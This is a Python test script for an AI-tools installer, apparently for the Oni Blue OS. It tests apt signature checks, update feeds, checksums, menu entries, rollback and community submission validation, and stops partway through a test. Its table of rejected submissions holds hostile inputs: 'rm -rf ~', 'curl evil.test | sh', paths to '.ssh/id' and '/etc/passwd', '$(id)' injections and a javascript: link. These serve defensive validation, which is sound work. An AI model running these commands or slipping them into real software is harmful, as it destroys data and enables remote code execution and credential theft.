#!/usr/bin/python3 -I
"""Offline test of /usr/libexec/oni-blue/ai-tools: how it reads the makers' download feeds
(signed apt repositories, electron-builder feeds), the menu entries it writes, and that a
failed install or update leaves the version before it in place. Also community tools: what
a submission may hold, and that only the approved file installs. bin/curl stands in for
curl and serves files from a folder; the apt repository is signed with a key made here.
Must end with "failed 0".
  scripts/test-ai-tools/run.py [path/to/ai-tools]   (an older copy, to see it fail)
"""
import base64
import contextlib
import fcntl
import hashlib
import importlib.machinery
import importlib.util
import io
import json
import os
import shutil
import struct
import subprocess
import sys
import tarfile
import tempfile

here = os.path.dirname(os.path.abspath(__file__))
TOOL = sys.argv[1] if len(sys.argv) > 1 else \
    os.path.join(here, '..', '..', 'system_files', 'usr', 'libexec', 'oni-blue', 'ai-tools')
tmp = tempfile.mkdtemp(prefix='ai-tools-test.')
web, fakes, signer = (os.path.join(tmp, n) for n in ('web', 'bin', 'signer'))
os.makedirs(fakes)
os.mkdir(signer, 0o700)
for n, to in (('update-desktop-database', 'true'), ('notify-send', 'true'), ('pgrep', 'false')):
    os.symlink(shutil.which(to), os.path.join(fakes, n))      # pgrep: the app isn't running
# A space in the home folder, like "Proton Pass" in a path: Exec= has to quote it
os.environ.update(HOME=os.path.join(tmp, 'my home'), FAKE_WEB=web, LC_ALL='C.UTF-8',
                  PATH=os.pathsep.join([os.path.join(here, 'bin'), fakes, '/usr/bin', '/bin']))
os.environ.pop('XDG_DATA_HOME', None)

sys.dont_write_bytecode = True                  # no __pycache__ next to ai-tools
loader = importlib.machinery.SourceFileLoader('ai_tools', TOOL)
m = importlib.util.module_from_spec(importlib.util.spec_from_loader('ai_tools', loader))
loader.exec_module(m)
tr = m.tr
passed = failed = 0


def check(what, ok, got=None):
    global passed, failed
    if ok:
        passed += 1
        print(f'  PASS {what}')
    else:
        failed += 1
        print(f'  FAIL {what}' + (f'\n       got: {got!r}' if got is not None else ''))


def put(url, data):
    """Serve data at url (bin/curl reads $FAKE_WEB/HOST/PATH); None takes it away."""
    p = os.path.join(web, url.split('://', 1)[1])
    if data is None:
        return os.remove(p)
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, 'wb') as f:
        f.write(data.encode() if isinstance(data, str) else data)


def mk(path, text='', mode=0o644):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, 'w') as f:
        f.write(text)
    os.chmod(path, mode)


def read(path, mode='r'):
    try:
        with open(path, mode) as f:
            return f.read()
    except OSError:
        return None


def run(fn, *args):
    """What fn returned, or the error it raised, and what it printed."""
    out, err = io.StringIO(), io.StringIO()
    with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
        try:
            got = fn(*args)
        except Exception as e:
            got = e.with_traceback(None)      # lets go of the app's lock, as the program's end would
    return got, out.getvalue(), err.getvalue()


def says(got, text, *args):
    """got is ai-tools' own error, with this message."""
    return isinstance(got, m.Fail) and str(got) == tr(text, *args)


def app(id):
    """A desktop app or code editor, by its id."""
    return next(p for r in m.ROWS for p in (r['app'], r['editor']) if p and p['id'] == id)


def targz(top, files):
    """A .tar.gz with one top folder: {path: (data, mode)}."""
    b = io.BytesIO()
    with tarfile.open(fileobj=b, mode='w:gz') as t:
        for name, (data, mode) in files.items():
            i = tarfile.TarInfo(f'{top}/{name}')
            i.size, i.mode, i.mtime = len(data), mode, 1700000000
            t.addfile(i, io.BytesIO(data))
    return b.getvalue()


try:
    print("== exec_quote: one argument of a menu entry's Exec= line")
    for arg, want in (('/home/a/.local/bin/x', '/home/a/.local/bin/x'),
                      ('/opt/Proton Pass/proton-pass', '"/opt/Proton Pass/proton-pass"'),
                      ('a"b`c$d', r'"a\\"b\\`c\\$d"'),
                      ('a\\b', r'"a\\\\b"'),
                      ('100%', '"100%%"')):
        check(f'{arg}  ->  {want}', m.exec_quote(arg) == want, m.exec_quote(arg))

    print('== A signed apt repository (Claude Desktop, ChatGPT, Amp Desktop, Devin Desktop)')

    def gpg(*args):
        return subprocess.run(['gpg', '--batch', '--quiet', '--yes', '--pinentry-mode', 'loopback',
                               '--passphrase', '', *args], env=dict(os.environ, GNUPGHOME=signer),
                              capture_output=True, check=True).stdout

    gpg('--quick-gen-key', 'Oni Blue test <test@example.invalid>', 'ed25519', 'sign', 'never')
    fpr = next(l.split(':')[9] for l in gpg('--with-colons', '--list-keys').decode().splitlines()
               if l.startswith('fpr:'))
    REPO = 'https://apt.test/repo'
    dists, index = f'{REPO}/dists/stable', f'main/binary-{m.DEB_ARCH}/Packages'
    packages = (
        f'Package: claude-desktop\nVersion: 1.0.9\nFilename: pool/claude-desktop_1.0.9.deb\nSHA256: {"9" * 64}\n\n'
        f'Package: claude-desktop\nVersion: 1.0.10\nFilename: pool/claude-desktop_1.0.10.deb\nSHA256: {"a" * 64}\n'
        'Description: Claude\n Version: 9.9 here is part of the description\n\n'
        f'Package: claude-desktop-beta\nVersion: 2.0\nFilename: pool/beta_2.0.deb\nSHA256: {"b" * 64}\n\n'
        'Package: claude-desktop\nVersion: 3.0\n').encode()           # no file to download: skipped
    release = (f'Origin: test\nSuite: stable\nMD5Sum:\n {"0" * 32} 1 {index}\n'
               f'SHA256:\n {"c" * 64} 1 main/binary-other/Packages\n'
               f' {hashlib.sha256(packages).hexdigest()} {len(packages)} {index}\n').encode()
    rel = os.path.join(tmp, 'Release')
    with open(rel, 'wb') as f:
        f.write(release)
    put(f'{REPO}/key.asc', gpg('--armor', '--export', fpr))
    put(f'{dists}/{index}', packages)
    put(f'{dists}/InRelease', gpg('--clearsign', '--output', '-', rel))
    s = dict(kind='apt', repo=REPO, key=f'{REPO}/key.asc', fpr=fpr, pkg='claude-desktop')
    want = ('1.0.10', f'{REPO}/pool/claude-desktop_1.0.10.deb', ('sha256', 'a' * 64))

    def latest_apt(s):
        with tempfile.TemporaryDirectory(dir=tmp) as w:
            return run(m.latest_apt, s, w)[0]

    got = latest_apt(s)
    check('the newest claude-desktop (1.0.10 is after 1.0.9), its address and SHA-256', got == want, got)
    got = latest_apt(dict(s, pkg='claude-code'))
    check('a package it lacks: none for this PC', says(got, '%1 has no package for this kind of PC.', REPO), got)
    got = latest_apt(dict(s, fpr='0' * 40))
    check("another key's fingerprint: refused",
          says(got, "The signing key of %1 doesn't match. Nothing was installed.", REPO), got)
    put(f'{dists}/{index}', packages.replace(b'1.0.10', b'6.6.6'))
    got = latest_apt(s)
    check('a changed package list: refused',
          says(got, "The package list of %1 doesn't check out. Nothing was installed.", REPO), got)
    put(f'{dists}/{index}', packages)
    put(f'{dists}/InRelease', gpg('--clearsign', '--output', '-', rel).replace(b'Origin: test', b'Origin: else'))
    got = latest_apt(s)
    check('a changed InRelease: refused',
          says(got, "The signature of %1 doesn't check out. Nothing was installed.", REPO), got)
    put(f'{dists}/Release', release)
    put(f'{dists}/Release.gpg', gpg('--detach-sign', '--armor', '--output', '-', rel))
    got = latest_apt(s)
    check('a bad InRelease but a good Release.gpg (Anthropic, 2026-12-18): Release.gpg', got == want, got)
    put(f'{dists}/InRelease', None)
    got = latest_apt(s)
    check('no InRelease: Release and Release.gpg', got == want, got)
    put(f'{dists}/Release', release.replace(b'Origin: test', b'Origin: else'))
    got = latest_apt(s)
    check('…a changed Release: refused',
          says(got, "The signature of %1 doesn't check out. Nothing was installed.", REPO), got)

    print("== The feed an Electron app's own updater reads (OpenCode Desktop)")
    oc = app('opencode-desktop')
    feed = oc['src']['url'].format(arch=oc['src']['arch'].get(m.ARCH, m.ARCH))

    def b64(b):
        return base64.b64encode(b).decode()

    put(feed, "version: '1.4.2'\nfiles:\n"
              f"  - url: opencode-desktop-linux.deb\n    sha512: {b64(b'd' * 64)}\n    size: 1\n"
              f"  - url: opencode-desktop-linux.AppImage\n    sha512: {b64(bytes(range(64)))}\n    size: 2\n"
              f"path: opencode-desktop-linux.AppImage\nsha512: {b64(b'p' * 64)}\n"
              "releaseDate: '2026-12-01T00:00:00.000Z'\n")
    got = run(m.latest, oc, tmp)[0]
    check('the AppImage next to the feed, with its SHA-512 in hex',
          got == ('1.4.2', feed.rsplit('/', 1)[0] + '/opencode-desktop-linux.AppImage',
                  ('sha512', bytes(range(64)).hex())), got)

    print('== Downloads that fail (bin/curl: GitHub answers 403, other addresses 404)')
    gh = app('github-copilot')
    got = run(m.latest, gh, tmp)[0]
    check("GitHub's hourly limit is named as such",
          says(got, "GitHub's hourly limit for this internet connection was reached. Try again in an hour."), got)
    got = run(m.fetch, 'https://nowhere.test/x')[0]
    check('anything else: check the internet connection',
          says(got, "Couldn't download %1. Check the internet connection and try again.", 'https://nowhere.test/x'), got)
    log = read(web + '.log').splitlines()
    check('every download gives up under 1 KB/s for a minute',
          log and all('--speed-limit 1024 --speed-time 60' in l for l in log), log[-1:])

    print('== Menu entries from a .deb, pointing at our copy (Claude Desktop)')
    cd = app('claude-desktop')
    r = m.root(cd)
    vd, start = f'{r}/1.0', f'{r}/current/usr/lib/claude-desktop/claude-desktop'
    apps, icons = f'{m.DATA}/applications', f'{m.DATA}/icons/hicolor'
    mk(f'{vd}/usr/lib/claude-desktop/claude-desktop', '#!/bin/sh\necho "$@"\n', 0o755)
    mk(f'{vd}/usr/lib/claude-desktop/chrome-sandbox')             # it's Chromium inside
    os.makedirs(f'{vd}/usr/bin')
    os.symlink('/usr/lib/claude-desktop/claude-desktop', f'{vd}/usr/bin/claude-desktop')
    mk(f'{vd}/usr/share/pixmaps/claude.png', 'png')
    mk(f'{vd}/usr/share/icons/hicolor/256x256/apps/claude-desktop.png', 'png')
    mk(f'{vd}/usr/share/applications/claude-desktop.desktop',
       '[Desktop Entry]\nName=Claude\nExec=/usr/bin/claude-desktop %u\nTryExec=claude-desktop\n'
       'Icon=/usr/share/pixmaps/claude.png\n\n[Desktop Action new-window]\nName=New window\n'
       'Exec="/usr/bin/claude-desktop" --new-window\n')
    os.symlink('1.0', f'{r}/current')
    files = set()
    got = run(m.menu_entries, cd, '1.0', files)[0]
    check('it goes through', got is None, got)
    entry = (read(f'{apps}/claude-desktop.desktop') or '').splitlines()
    check('Exec= starts our copy, quoted, with the keyring flag',
          f'Exec="{start}" --password-store=gnome-libsecret %u' in entry, entry)
    check("…in the app's actions too, keeping their arguments",
          f'Exec="{start}" --password-store=gnome-libsecret --new-window' in entry, entry)
    check('TryExec= is the bare path', f'TryExec={start}' in entry, entry)
    check("Icon= names the package's icon, copied out",
          'Icon=claude' in entry and os.path.isfile(f'{icons}/512x512/apps/claude.png'), entry)
    check("the package's icon theme is copied", os.path.isfile(f'{icons}/256x256/apps/claude-desktop.png'))
    launcher = f'{m.LOCAL_BIN}/claude-desktop'
    got = subprocess.run([launcher, 'two words'], capture_output=True, text=True).stdout \
        if os.access(launcher, os.X_OK) else None
    check('~/.local/bin/claude-desktop starts it with the flag and passes arguments on',
          got == '--password-store=gnome-libsecret two words\n', got)
    check('all of it is listed, for removing it later',
          {f'{apps}/claude-desktop.desktop', f'{icons}/512x512/apps/claude.png',
           f'{icons}/256x256/apps/claude-desktop.png', launcher} <= files, files)

    print('== A .tar.gz app (Antigravity): an install that fails, an update that fails, an update')
    ag = app('antigravity')
    r = m.root(ag)
    mk(f'{m.LOCAL_BIN}/agy', '#!/bin/sh\n', 0o755)                 # its command line is installed
    url = ('https://storage.googleapis.com/antigravity-public/antigravity-hub/1.2.3-456/'
           f'linux-{ag["src"]["arch"].get(m.ARCH, m.ARCH)}/Antigravity.tar.gz')
    put(ag['src']['url'], f'<a href="{url}">Download for Linux</a>')

    def asar(files):
        """An Electron .asar archive: the size of its JSON header, the header, the files."""
        head, data = {}, b''
        for n, b in files.items():
            head[n] = dict(size=len(b), offset=str(len(data)))
            data += b
        j = json.dumps(dict(files=head)).encode()
        pickle = struct.pack('<I', len(j)) + j + b'\0' * (-len(j) % 4)
        return struct.pack('<III', 4, len(pickle) + 4, len(pickle)) + pickle + data

    def tarball(asar_files):
        b = io.BytesIO()
        with tarfile.open(fileobj=b, mode='w:gz') as t:
            for name, data, mode in (('antigravity-app', b'#!/bin/sh\n', 0o755), ('chrome-sandbox', b'', 0o755),
                                     ('resources/app.asar', asar(asar_files), 0o644)):
                i = tarfile.TarInfo('Antigravity/' + name)
                i.size, i.mode, i.mtime = len(data), mode, 1700000000
                t.addfile(i, io.BytesIO(data))
        return b.getvalue()

    put(url, tarball({'package.json': b'{}'}))                    # no icon.png: a KeyError, not a Fail
    got, out, err = run(m.install_app, ag)
    check('an install that fails on something unexpected says why in a line, not a traceback',
          got is False and "KeyError: 'icon.png'" in out.splitlines(), (got, out, err))
    check('…and leaves nothing behind', not os.path.exists(r), os.path.exists(r) and os.listdir(r))

    mk(f'{r}/.dl.other/download')                                  # another first install, still running
    with open(f'{r}/.lock', 'w') as held:
        fcntl.flock(held, fcntl.LOCK_EX | fcntl.LOCK_NB)
        got, out, err = run(m.install_app, ag)
    check('a second install while one runs says so', got is False and tr(
        '%1 is already being installed or updated. Try again in a few minutes.', ag['name']) in out, (got, out, err))
    check("…and leaves the running one's files alone", os.path.isfile(f'{r}/.dl.other/download'))
    shutil.rmtree(r, ignore_errors=True)

    mk(f'{r}/1.0.0/antigravity-app', '#!/bin/sh\n', 0o755)
    os.symlink('1.0.0', f'{r}/current')
    mk(f'{r}/.dl.cut-off/download')                                # what runs that were cut off left
    mk(f'{r}/.0.9.new/antigravity-app')
    for a, ver in ((gh, '0.1'), (oc, '1.4.2')):                    # installed; OpenCode is up to date
        mk(f'{m.root(a)}/{ver}/{a["id"]}.AppImage', '', 0o755)
        os.symlink(ver, f'{m.root(a)}/current')
    # OpenCode was unpacked before chrome-sandbox was looked for, with a menu entry from then:
    # the daily run takes chrome-sandbox out of the AppImage and gives the entry the keyring flag
    ocv = f'{m.root(oc)}/1.4.2'
    mk(f'{ocv}/{oc["id"]}.AppImage', '#!/bin/sh\n[ "$2" = chrome-sandbox ] && mkdir -p squashfs-root '
       '&& : > squashfs-root/chrome-sandbox\n', 0o755)
    for e in (f'{ocv}/meta/squashfs-root/opencode.desktop', f'{apps}/opencode.desktop'):
        mk(e, '[Desktop Entry]\nName=OpenCode\nExec=opencode %U\n')
    mk(f'{m.root(oc)}/files', f'{apps}/opencode.desktop\n')
    got, out, err = run(m.update_apps, ['antigravity', 'github-copilot', 'opencode-desktop'])
    check('the daily update says it failed', got is False, (got, err))
    check("…with each app's error on a line of its own",
          f"{ag['name']}: KeyError: 'icon.png'" in err.splitlines() and f"{gh['name']}: " + tr(
              "GitHub's hourly limit for this internet connection was reached. Try again in an hour.")
          in err.splitlines(), err)
    check('…and still updates the apps after them', tr('%1 %2 is up to date.', oc['name'], '1.4.2')
          in out.splitlines(), out)
    check('…and an AppImage unpacked before the keyring flag gets it in its menu entry',
          '--password-store=gnome-libsecret' in (read(f'{apps}/opencode.desktop') or ''),
          read(f'{apps}/opencode.desktop'))
    check('Antigravity keeps the version it had', os.path.islink(f'{r}/current')
          and os.readlink(f'{r}/current') == '1.0.0', sorted(os.listdir(r)))
    check('…and the new copy is gone, and what the cut-off runs left',
          sorted(os.listdir(r)) == ['.lock', '1.0.0', 'current'], sorted(os.listdir(r)))

    put(url, tarball({'package.json': b'{}', 'icon.png': b'PNG'}))
    got, out, err = run(m.update_apps, ['antigravity'])
    check('with a good download it updates', got is True and os.readlink(f'{r}/current') == '1.2.3', (got, err))
    check('…and keeps the version before it',
          sorted(os.listdir(r)) == ['.lock', '1.0.0', '1.2.3', 'current', 'files'], sorted(os.listdir(r)))
    entry = (read(f'{apps}/antigravity.desktop') or '').splitlines()
    check('its menu entry starts our copy, quoted, with the keyring flag',
          f'Exec="{r}/current/antigravity-app" --password-store=gnome-libsecret %U' in entry, entry)
    check('its icon comes out of app.asar',
          'Icon=antigravity' in entry and read(f'{icons}/512x512/apps/antigravity.png', 'rb') == b'PNG', entry)

    link = f'{apps}/antigravity-url-handler.desktop'
    check('its links get a hidden entry of their own', {'NoDisplay=true', 'MimeType=x-scheme-handler/antigravity;',
          f'Exec="{r}/current/antigravity-app" --password-store=gnome-libsecret %U'}
          <= set((read(link) or '').splitlines()), read(link))
    check('…which Open never starts', m.app_start(ag) == ['gio', 'launch', f'{apps}/antigravity.desktop'], m.app_start(ag))
    os.remove(link)                                                # installed before links had an entry
    mk(f'{r}/files', '\n'.join(sorted(m.recorded(ag) - {link})) + '\n')
    got, out, err = run(m.update_apps, ['antigravity'])
    check('…and an app installed before gets it at the daily update, without a new version',
          got is True and read(link) and link in m.recorded(ag), (got, err))

    print("== An app with its own installer (Hermes Desktop): its links' entry")
    he = app('hermes-desktop')
    hp = os.path.expanduser(he['src']['paths'][0])
    hl = f'{apps}/hermes-desktop-url-handler.desktop'
    run(m.update_apps, ['hermes-desktop'])
    check('not installed: none', not os.path.exists(hl))
    mk(hp, '#!/bin/sh\n', 0o755)
    run(m.update_apps, ['hermes-desktop'])
    check('installed: written at the daily update', 'MimeType=x-scheme-handler/hermes;' in (read(hl) or ''), read(hl))
    he['src'] = dict(he['src'], remove=f'rm -f "{hp}"')
    run(m.remove_app, he)
    check('…and gone with the app', not os.path.exists(hl) and not os.path.exists(hp))

    print("== A code editor on its own (Antigravity IDE): a feed with the SHA-256, a space in the address")
    ide = app('antigravity-ide')
    rr = m.root(ide)
    os.remove(f'{m.LOCAL_BIN}/agy')                                # no command line: an editor doesn't need it
    arch = ide['src']['arch'].get(m.ARCH, m.ARCH)
    dl = f'https://edgedl.me.gvt1.com/edgedl/antigravity/stable/2.10.0-5643617398816768/linux-{arch}/Antigravity IDE.tar.gz'
    tb = targz('Antigravity IDE', {'antigravity-ide': (b'#!/bin/sh\n', 0o755), 'chrome-sandbox': (b'', 0o755),
                                   'resources/app/resources/linux/code.png': (b'IDEPNG', 0o644)})
    feed = ide['src']['url'].format(arch=arch)
    put(dl.replace(' ', '%20'), tb)
    put(feed, json.dumps(dict(version='e7125479', url=dl, sha256hash='0' * 64)))
    got, out, err = run(m.install_app, ide)
    check("a download that doesn't match the feed's SHA-256 isn't installed",
          got is False and tr("The download doesn't match its checksum. Nothing was installed.") in out
          and not os.path.exists(f'{rr}/current'), (got, out, err))
    put(feed, json.dumps(dict(version='e7125479', url=dl, sha256hash=hashlib.sha256(tb).hexdigest())))
    got, out, err = run(m.install_app, ide)
    check('with the right one it installs, named by the version in its address',
          got is True and os.readlink(f'{rr}/current') == '2.10.0-5643617398816768', (got, out, err))
    check("…without installing Antigravity's command line", not os.path.exists(f'{m.LOCAL_BIN}/agy'))
    entry = (read(f'{apps}/antigravity-ide.desktop') or '').splitlines()
    check('…with a menu entry and icon of its own',
          f'Exec="{rr}/current/antigravity-ide" --password-store=gnome-libsecret %U' in entry
          and read(f'{icons}/512x512/apps/antigravity-ide.png', 'rb') == b'IDEPNG', entry)

    print("== Zed: GitHub's checksum, its own menu entry and icons, and a variable it starts with")
    zed = app('zed')
    rz = m.root(zed)
    tb = targz('zed.app', {
        'bin/zed': (b'#!/bin/sh\necho "$ZED_UPDATE_EXPLANATION|$*"\n', 0o755),
        'libexec/zed-editor': (b'', 0o755),
        'share/applications/dev.zed.Zed.desktop': (b'[Desktop Entry]\nName=Zed\nExec=zed %U\nIcon=zed\n'
                                                   b'[Desktop Action NewWorkspace]\nExec=zed --new %U\n', 0o644),
        'share/icons/hicolor/512x512/apps/zed.png': (b'ZEDPNG', 0o644)})
    asset = f'https://github.com/zed-industries/zed/releases/download/v1.32.0/zed-linux-{m.ARCH}.tar.gz'
    put(asset, tb)
    put('https://api.github.com/repos/zed-industries/zed/releases/latest', json.dumps(dict(
        tag_name='v1.32.0', assets=[dict(name=f'zed-linux-{m.ARCH}.tar.gz', browser_download_url=asset,
                                         digest='sha256:' + hashlib.sha256(tb).hexdigest())])))
    got, out, err = run(m.install_app, zed)
    check('it installs', got is True and os.readlink(f'{rz}/current') == '1.32.0', (got, out, err))
    entry = (read(f'{apps}/dev.zed.Zed.desktop') or '').splitlines()
    want = f'env "ZED_UPDATE_EXPLANATION={zed["env"]["ZED_UPDATE_EXPLANATION"]}" "{rz}/current/bin/zed"'
    check("its own menu entry, with the window's name, starts our copy with the variable",
          f'Exec={want} %U' in entry and f'Exec={want} --new %U' in entry, entry)
    check("…and no second entry of ours", not os.path.exists(f'{apps}/zed.desktop'))
    check('its icons are copied', read(f'{icons}/512x512/apps/zed.png', 'rb') == b'ZEDPNG')
    got = subprocess.run([f'{m.LOCAL_BIN}/zed', 'a b'], capture_output=True, text=True).stdout
    check('~/.local/bin/zed starts it with the variable too, and passes arguments on',
          got == f'{zed["env"]["ZED_UPDATE_EXPLANATION"]}|a b\n', got)

    print("== Kiro's feed: the release's tarball, not its certificate or signature")
    kiro = app('kiro')
    arch = kiro['src']['arch'].get(m.ARCH, m.ARCH)
    base = f'https://prod.download.desktop.kiro.dev/releases/stable/linux-{arch}/signed/1.7.2/tar/'
    put(kiro['src']['url'].format(arch=arch), json.dumps(dict(currentRelease='1.7.2', releases=[
        dict(version='1.7.2', updateTo=dict(url=base + n)) for n in
        ('certificate.pem', f'kiro-ide-1.7.2-stable-linux-{arch}.tar.gz', 'signature.bin')] + [
        dict(version='1.7.1', updateTo=dict(url=base.replace('1.7.2', '1.7.1') + 'kiro-ide-1.7.1.tar.gz'))])))
    got, out, err = run(m.latest, kiro, tmp)
    check('it picks 1.7.2\'s .tar.gz', got == ('1.7.2', base + f'kiro-ide-1.7.2-stable-linux-{arch}.tar.gz', None), got)

    print("== What the window says: every row's facts, and how each form installs")
    repo = os.path.join(here, '..', '..')
    m.FACTS = os.path.join(repo, 'system_files', 'usr', 'share', 'oni-blue', 'ai-tools-app', 'facts.json')
    facts = m.facts()
    missing = [r['id'] for r in m.ROWS if r['id'] not in facts]
    check('every row has its facts', not missing, missing)
    extra = sorted(set(facts) - {r['id'] for r in m.ROWS})
    check('no facts for a row that is gone', not extra, extra)
    bad = [(i, k, f[k]) for i, f in facts.items() for k in ('site', 'code', 'docs') if f[k] and not f[k].startswith('https://')]
    check('every link is https', not bad, bad)
    bad = [i for i, f in facts.items() if f['kind'] not in ('open', 'source', 'mixed', 'closed')
           or (f['kind'] != 'closed') != bool(f['license'])]
    check('each license is open, source, mixed or closed, with its name unless closed', not bad, bad)
    bad = [i for i, f in facts.items() if not f['about'] or not f['needs']]
    check('each says what it does and what you need', not bad, bad)
    hows = {p['id']: m.how(p) for p in m.parts()}
    bad = [i for i, h in hows.items() if not h['src'] or not h['where'] or h['method'] not in
           ('script', 'pypi', 'npm', 'oni', 'release', 'apt', 'github', 'download', 'own', 'built')]
    check('every form says where it comes from and where it goes', not bad, bad)
    bad = [i for i, h in hows.items() if any(w.startswith('~/') is False and not w.startswith('/') for w in h['where'])
           or any(u != w and w.startswith(u + '/') for w in h['where'] for u in h['where'])]
    check('its folders are paths, none inside another', not bad, bad)
    bad = [i for i, h in hows.items() if h['check'] not in ('', 'none', 'signature', 'sha256', 'sha512')]
    check('what is checked is known', not bad, bad)
    clis = [p for p in m.parts() if 'src' not in p and m.ROWS[[r['cli'] for r in m.ROWS].index(p)]['group'] != m.PASSWORDS]
    bad = [p['id'] for p in clis if p['id'] != 'muse' and not hows[p['id']]['updates']]
    check('every command line says how it updates (Muse has no updater of its own)', not bad, bad)
    check("Ollama: Oni Blue's installer, SHA-256, its own folder too",
          hows['ollama']['method'] == 'oni' and hows['ollama']['check'] == 'sha256'
          and '~/.local/share/ollama' in hows['ollama']['where'], hows['ollama'])
    check('Hermes Desktop: built on this PC, updated by hermes update',
          hows['hermes-desktop']['method'] == 'built' and hows['hermes-desktop']['updates'] == 'hermes update',
          hows['hermes-desktop'])
    check('Emdash starts with its usage reports off, and says so',
          app('emdash')['env'] == {'TELEMETRY_ENABLED': 'false'} and hows['emdash']['note'], app('emdash'))
    rows = m.as_json()
    check('a command line in the window has no src (the window tells apps by it)',
          all('src' not in r['cli'] for r in rows if r['cli']))
    check('Herdr is in Agent managers', next(r for r in rows if r['id'] == 'herdr')['group'] == 'managers')
    words = os.path.join(repo, 'system_files', 'usr', 'share', 'oni-blue', 'ai-tools-app', 'translations')
    notes = [h['note'] for h in hows.values() if h['note']]
    bad = [(f, n) for f in sorted(os.listdir(words)) for n in notes if n not in json.load(open(os.path.join(words, f)))]
    check("every form's note is translated (the window translates it)", not bad, bad[:3])
    got, out, err = run(m.info, m.find(['claude-code'])[0])
    check('ai-tools info: links, license and how each form installs',
          got == 0 and 'https://code.claude.com/docs/en/setup' in out and 'Closed source' in out
          and 'downloads.claude.ai/claude-desktop/apt/stable' in out and '~/.local/bin/claude' in out, out)

    # Update now (the window's Update buttons): each form's own way, scripts stubbed
    p = {q['id']: q for q in m.parts()}
    us = {i: m.update_script(p[i]) for i in ('grok', 'claude-code', 'codex', 'moltis', 'muse', 'ollama',
                                             'hermes-desktop', 'factory-desktop')}
    check('update: its update command, else its install again, Ollama by its updater',
          us['grok'] == 'grok update' and us['claude-code'] == p['claude-code']['install']
          and us['codex'] == p['codex']['install'] and us['moltis'] == p['moltis']['install']
          and us['muse'] == p['muse']['install'] and us['ollama'] == '/usr/libexec/oni-blue/ollama-update'
          and us['hermes-desktop'] == 'hermes update'
          and us['factory-desktop'] == p['factory-desktop']['src']['install'], us)
    ran, real = [], (m.run, m.installed, m.update_app)
    try:
        m.run = lambda s: ran.append(s) or s != 'grok update'
        m.installed = lambda q: q['id'] != 'kilo'
        m.update_app = lambda a, timer=False: ran.append('app:' + a['id'])
        got, out, err = run(m.update_parts, m.find(['hermes', 'hermes-desktop', 'claude-desktop']))
        check('update: Hermes and its app run hermes update once; a downloaded app its own way',
              got is True and ran == ['hermes update', 'app:claude-desktop']
              and tr('%1 is up to date.', 'Hermes Agent') in out, (ran, out))
        ran.clear()
        got, out, err = run(m.update_parts, m.find(['grok', 'kilo', 'claude-code']))
        check("update: a failed one and one that isn't installed say so, the rest still run",
              got is False and ran == ['grok update', p['claude-code']['install']]
              and tr("%1 couldn't be updated. The lines above say why.", 'Grok Build CLI') in out
              and tr("%1 isn't installed.", 'Kilo') in out, (ran, out))
    finally:
        m.run, m.installed, m.update_app = real

    print('== Community tools: a good submission installs, a bad one is never listed')
    comm, prog = os.path.join(tmp, 'community'), b'#!/bin/sh\necho demo 1.0\n'
    m.COMMUNITY_DIR = comm
    langs = [f[:-5] for f in os.listdir(words)]
    b = io.BytesIO()
    with tarfile.open(fileobj=b, mode='w:gz') as t:
        i = tarfile.TarInfo('demo-1.0/demo-tool')
        i.size, i.mode = len(prog), 0o755
        t.addfile(i, io.BytesIO(prog))
    good = dict(id='demo-tool', name='Demo Tool', by='Somebody', about='Does a demo in the terminal.',
                needs='Nothing.', site='https://demo.test', docs='', license='MIT', repo='somebody/demo',
                type='cli', command='demo-tool', version='1.0', tag='v1.0',
                downloads={a: dict(file='demo-1.0.tar.gz', sha256=hashlib.sha256(b.getvalue()).hexdigest(),
                                   program='demo-1.0/demo-tool') for a in m.BOTH},
                submitted_by='somebody', translations={n: dict(about='Demo.', needs='Demo.') for n in langs})
    ours = list(m.ROWS)

    def listed(t, stem='demo-tool'):
        """Its row, from a folder with only this submission."""
        shutil.rmtree(comm, ignore_errors=True)
        mk(f'{comm}/{stem}.json', t if isinstance(t, str) else json.dumps(t))
        m.ROWS[:] = ours
        m.community_rows()
        return m.ROWS[len(ours)] if len(m.ROWS) > len(ours) else None

    def dl(**k):
        return {a: dict(good['downloads'][a], **k) for a in m.BOTH}

    check('nothing wrong with the good one', m.community_bad(good, 'demo-tool') == [], m.community_bad(good, 'demo-tool'))
    r = listed(good)
    check('it is listed under Community, with who sent it and its words',
          r and m.as_json()[-1]['group'] == 'community' and m.as_json()[-1]['community'] == 'somebody'
          and m.as_json()[-1]['about'] == good['about'], r)
    evil = {
        'a command in the name': dict(name='x"; rm -rf ~; "'), 'markup in the text': dict(about='<b>Best tool ever</b>'),
        'a hidden right-to-left mark': dict(about='A tool \u202e that hides'), 'a new line': dict(needs='Nothing.\nReally'),
        'a shell command as the command': dict(command='demo;id'), 'a path as the command': dict(command='../../.bashrc'),
        'a command AI Tools has': dict(command='claude'), 'a command the system has': dict(command='ls'),
        'an id AI Tools has': dict(id='codex'), "an id that isn't the file's name": dict(id='other-tool'),
        'a project that is an address': dict(repo='https://evil.test/x'), 'a project out of GitHub': dict(repo='../../evil'),
        'a tag that climbs': dict(tag='v1/../../../other/releases'), 'a javascript link': dict(site='javascript:alert(1)'),
        'an http link': dict(site='http://demo.test'), 'a field of its own': dict(install='curl evil.test | sh'),
        'a program that climbs': dict(downloads=dl(program='../../.ssh/id')),
        'a program from the root': dict(downloads=dl(program='/etc/passwd')),
        'a program with a command in it': dict(downloads=dl(program='demo$(id)')),
        'a file that is an address': dict(downloads=dl(file='../../evil.tar.gz')),
        'no checksum': dict(downloads=dl(sha256='')), 'a checksum that is a command': dict(downloads=dl(sha256='$(id)' + 'a' * 59)),
        'a kind we do not take': dict(downloads=dl(file='setup.rpm')), 'no downloads': dict(downloads={}),
        'another computer': dict(downloads={'riscv64': good['downloads']['x86_64']}), 'a list for a name': dict(name=['x']),
        'withdrawn that is a word': dict(withdrawn='no'), 'a missing language': dict(translations={'de': dict(about='Demo.', needs='Demo.')}),
        'markup in a translation': dict(translations=dict(good['translations'], de=dict(about='<img src=x>', needs='Demo.')))}
    bad = [k for k, v in evil.items() if listed(dict(good, **v), 'codex' if v.get('id') == 'codex' else 'demo-tool')]
    check(f'{len(evil)} bad ones: none is listed', not bad, bad)
    bad = [k for k, v in (('not JSON', '{'), ('a list', '[]'), ('a number', '1'), ('empty', '')) if listed(v)]
    check("a file that isn't an object isn't listed, and the list still loads", not bad, bad)

    c = listed(good)['cli']
    url, p = 'https://github.com/somebody/demo/releases/download/v1.0/demo-1.0.tar.gz', f'{m.LOCAL_BIN}/demo-tool'
    put(url, b.getvalue() + b'x')
